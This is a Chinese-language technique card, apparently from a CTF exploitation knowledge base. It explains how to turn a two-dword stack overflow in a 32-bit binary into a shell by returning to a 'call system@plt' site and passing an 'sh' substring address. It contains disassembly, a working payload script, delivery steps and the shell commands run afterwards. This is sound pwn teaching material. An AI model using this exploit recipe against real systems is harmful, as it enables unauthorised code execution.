---
id: ret2call-site-skip-push-arg-from-stack
name: 后门参数是诱饵串时：ret 到函数体内 call 位点，用栈上下一 dword 当参数
description: 溢出窗口只够 2 个 dword 且后门 system 参数是诱饵串时，ret 到后门体内 call func@plt 指令位点跳过 push，让 arg1 取自栈上第 2 个 dword，指向串内子串
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-07
---

# 后门参数是诱饵串时：ret 到函数体内 call 位点，用栈上下一 dword 当参数

## 触发信号
- 32 位非 PIE 二进制，`nm` 有后门（如 `shell`），但后门体是 `push $<str>; call system@plt`，参数是一条**诱饵字符串**（含 `?`/`*` 通配符、或指向不存在的路径）。
- 直接 `pad + p32(backdoor)` 远程回显 `sh: 1: /bbbb.../sh: not found` —— 因为 `system(cmd)` 实际是 `/bin/sh -c "<cmd>"`，sh 先做 pathname expansion；原题环境靠 glob 恰好展开成有效路径，复刻容器无匹配则字面路径交给 execve 直接失败。**后门入口是死路，别反复调偏移**。
- 溢出窗口极小：`read(0, ebp-0x18, 0x24)` → 偏移 0x1c，返回地址后只剩 8 字节 = 2 个 dword。放不下「返回地址 + 假返回 + 参数」三槽，团队误判「溢出不够，无解」。

## 步骤
1. **算清预算**：`偏移 = buf 偏移 + 4(saved ebp)`；`可控 dword 数 = (read 上限 - 偏移) / 4`。本例 `(0x24-0x1c)/4 = 2`。
2. **反汇编后门体，定位 `call func@plt` 的指令地址**（不是函数入口）：
   ```
   8048524: 68 50 86 04 08   push $0x8048650      ← 诱饵串，要跳过
   8048529: e8 b2 fe ff ff   call 0x80483e0 <system@plt>   ← 目标位点
   804852e: 83 c4 10         add $0x10,%esp        ← call 压入的返回地址
   ```
3. **推演栈机制**（这是本卡核心）：`vulnerable` 的 `ret` 弹出第 1 个 dword 进 eip，此时 esp 恰好指向第 2 个 dword；执行 `call system@plt` 时它自己压返回地址（0x804852e），进入 system 后 `arg1 = [esp_at_call + 4]` = **第 2 个 dword**。于是「返回地址」与「arg1」两个槽刚好用满 8 字节，且假返回地址天然合法（0x804852e 是真实指令），受监控靶机上父进程不会 SIGSEGV。
4. **参数指向串内子串**：二进制里没有 `/bin/sh` 时，指向任何以 `sh\0` 结尾的中间地址即可，`system("sh")` → `/bin/sh -c sh` → 从 PATH 起真 shell。本例诱饵串 `/bbbbbbbbin_what_the_f?ck__--??/sh\0` 的 `sh\0` 在 `0x8048650+32 = 0x8048670`。
5. **地址必须用 `objdump -s -j .rodata` 逐字节核实**，不能凭字符串目测长度心算：
   ```
   8048668 6b5f5f2d 2d3f3f2f 73680000   k__--??/sh..
   ```
   `73 68 00` 亲见 → `sh` 起点 0x8048670，NUL 在 0x8048672。串长 35 字节（含 NUL），不是目测的 32/34。
6. **payload 恰好等于 read 上限**：
   ```python
   import struct
   p32 = lambda x: struct.pack('<I', x)
   payload = b'A'*0x1c + p32(0x08048529) + p32(0x08048670)
   assert len(payload) == 0x24
   ```
7. **投递时序（本次踩坑点）**：`read` 会**吃满** 0x24 字节。若把 payload 与命令文本拼成一次投递，命令前 8 字节会被 read 吞进栈，shell 收到的是残缺命令 → 回显 `sh: 1: Syntax error: ")" unexpected`。正确做法：**先单独发 36 字节 payload（不带换行），再发命令行**（`echo PWNED; id; cat /flag; echo DONE`）。若工具只能一次投递，则把命令放在第 37 字节之后并接受前 8 字节被吞，用 `;` 分隔保证后续命令仍执行。
8. **回显判据**：出现 `sh: 1: Syntax error` 说明 system 已被调用、arg1 确实取自栈上第 2 个 dword（通路成立，只是命令被污染）；出现 `PWNED` + `uid=` 说明 shell 真实。

## 证据
- 反汇编：`8048524 push $0x8048650` / `8048529 call 0x80483e0 <system@plt>` / `804852e add $0x10,%esp`；`vulnerable` 中 `sub $0x18,%esp` + `push $0x24` + `lea -0x18(%ebp),%eax` + `call read@plt`。
- `.rodata` 逐字节：`0x8048650` 起 `/bbbbbbbbin_what_the_f?ck__--??/sh\x00`，NUL 索引 34 → 地址 0x8048672，`sh` 起点 0x8048670。
- 远程：先发 36 字节 payload 再发命令 → `PWNED / uid=1000(ctf) / <flag> / DONE`；把命令拼在同一次投递 → `sh: 1: Syntax error: ")" unexpected`。

## 坑
- **别 ret 到后门入口**：参数是诱饵串时必失败，且失败回显（`not found`）容易被误读成「偏移错」。
- **别用 `0xdeadbeef` 之类假返回地址**：call 位点技巧天然给出合法返回地址（call 的下一条指令），这也是受监控靶机不杀进程组的关键。
- **子串地址必须 objdump -s 亲见**：`?`/`-` 等字符让目测长度极易差 1~2 字节，打空后表现为 `sh: 1: : not found` 或直接崩。
- **read 精确长度会吞后续命令**：payload 长度 == read 上限时，命令必须分开发送。
